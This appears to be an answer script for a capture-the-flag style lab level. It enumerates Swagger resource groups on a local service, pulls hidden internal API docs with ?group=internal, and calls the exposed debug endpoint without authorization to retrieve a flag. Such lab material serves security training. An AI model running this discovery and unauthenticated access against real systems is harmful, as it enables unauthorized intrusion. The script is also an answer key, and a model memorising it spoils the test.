"""L2 隐藏分组 —— 答案脚本。

思路：默认 api-docs 干净；先看 /swagger-resources 拿分组名，
再用 ?group=internal 取到藏起来的接口，最后未授权调用。
端口 19701。
"""

from _util import check, find_flag, req_json

PORT = 19701


def run():
    print("\n[L2 隐藏分组] port %d" % PORT)
    results = []

    s, resources = req_json(PORT, "/swagger-resources")
    names = [x.get("name") for x in resources] if isinstance(resources, list) else []
    results.append(check("GET /swagger-resources", s == 200 and "internal" in names, "groups=%s" % names))

    s, plain = req_json(PORT, "/v2/api-docs")
    plain_paths = plain.get("paths", {}) if isinstance(plain, dict) else {}
    target = "/api/internal/debug"
    results.append(check("默认文档不含目标接口", s == 200 and target not in plain_paths, "HTTP %d" % s))

    s, hidden = req_json(PORT, "/v2/api-docs?group=internal")
    hidden_paths = hidden.get("paths", {}) if isinstance(hidden, dict) else {}
    results.append(check("GET /v2/api-docs?group=internal", s == 200 and target in hidden_paths, "HTTP %d" % s))

    s, resp = req_json(PORT, target)
    flag = find_flag(resp)
    results.append(check("GET %s (未授权调用)" % target, s == 200 and flag is not None, "HTTP %d" % s))

    if flag:
        print("  >> FLAG: %s" % flag)
    return all(results)
